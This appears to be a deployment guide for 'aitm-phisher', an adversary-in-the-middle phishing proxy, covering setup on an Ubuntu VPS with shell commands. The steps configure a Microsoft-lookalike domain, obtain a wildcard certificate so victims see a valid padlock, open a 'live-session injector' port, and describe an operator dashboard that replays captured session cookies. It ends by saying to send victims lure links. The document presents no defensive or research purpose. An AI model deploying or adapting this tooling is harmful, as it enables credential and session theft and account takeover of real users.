# Deploy to an Ubuntu VPS (headless, SSH-run)

> **Shortcut:** the Docker installer (`./install.sh`) automates everything below
> — see `docs/INSTALL.md`. This file is the manual/native path.

Runs the proxy on a public server, no GUI and no router port-forwarding. You
drive it over SSH. Assumes a fresh Ubuntu 22.04/24.04 with a public IPv4 and the
domain already in Cloudflare (grey-cloud records).

> 1 GB RAM is enough; 2 GB is comfortable. Ports **80, 443 and 8443** are used.

## 0. DNS
In Cloudflare, the apex `A` and `*` A records must point at **this VPS's public
IP** (DNS-only, orange cloud OFF). `scripts/cf-setup.cjs` does that in step 3.

## 1. Packages + code
```bash
sudo apt-get update
sudo apt-get install -y nodejs npm git rsync build-essential python3
# if node < 20: curl -fsSL https://deb.nodesource.com/setup_20.x | sudo -E bash - && sudo apt-get install -y nodejs

sudo mkdir -p /opt/aitm-phisher && sudo chown "$USER" /opt/aitm-phisher
```
Copy the project up (from the dev box):
```bash
rsync -az --exclude node_modules --exclude data --exclude certs \
  ./aitm-phisher/ user@VPS:/opt/aitm-phisher/
```
Then on the VPS:
```bash
cd /opt/aitm-phisher
ELECTRON_SKIP_BINARY_DOWNLOAD=1 npm install --omit=dev
```

## 2. Config
```bash
mkdir -p ~/.config/aitm-phisher/data
cat > ~/.config/aitm-phisher/data/setup.json <<'JSON'
{
  "completed": true,
  "baseDomain": "microsoft-login-verify.online",
  "httpPort": 80,
  "httpsPort": 443,
  "livePort": 8443,
  "certMode": "acme",
  "acmeChallenge": "dns-01",
  "acmeStaging": false,
  "acmeEmail": ""
}
JSON
```

## 3. Cloudflare records + wildcard cert
```bash
CF_IP=$(curl -s https://api.ipify.org)          # confirm this is the VPS IP
node scripts/cf-setup.cjs <CF_API_TOKEN> microsoft-login-verify.online "$CF_IP"
node scripts/issue-cert.cjs            # staging sanity
node scripts/issue-cert.cjs prod       # production wildcard
```
The token needs **Zone → DNS → Edit** and **Zone → Zone → Read** on the zone.
DNS-01 needs only outbound 443; no inbound required for issuance.

## 4. Firewall
```bash
sudo ufw allow 80/tcp
sudo ufw allow 443/tcp
sudo ufw allow 8443/tcp     # live-session injector
sudo ufw enable
```
Open the same three ports in your provider's security group / firewall.

## 5. Run
```bash
sudo cp deploy/aitm-phisher.service /etc/systemd/system/
sudo useradd -r -m -s /usr/sbin/nologin aitm 2>/dev/null || true
sudo chown -R aitm:aitm /opt/aitm-phisher ~/.config/aitm-phisher
# point the unit's AITM_HOME at the aitm user's home, then:
sudo systemctl daemon-reload
sudo systemctl enable --now aitm-phisher
journalctl -u aitm-phisher -f
```
Try it first with `npm run serve` in the foreground if you prefer.

## 6. Operator workflow
From your laptop:
```bash
ssh -L 8787:127.0.0.1:8787 user@VPS
```
open `http://localhost:8787` → captured sessions with an **Open live** button
(302s your browser into the planted-cookie session). Send victims to
`https://<apex>/?l=<lure>`.

## Notes
- **DNS-only** records are required: Cloudflare's orange cloud terminates TLS and
  breaks the per-host SNI the proxy relies on.
- The Let's Encrypt wildcard covers every phish subdomain, so victims get a valid
  padlock with no CA install. (Deep-drift hosts fall back to the local app CA.)
- The live-session URL is `https://<apex>:8443/…`; that's why 8443 is opened.
- Data (`setup.json`, `aitm.sqlite`, `certs/`) lives in `$AITM_HOME`
  (`~/.config/aitm-phisher`). Back it up; it holds captures + the ACME key.
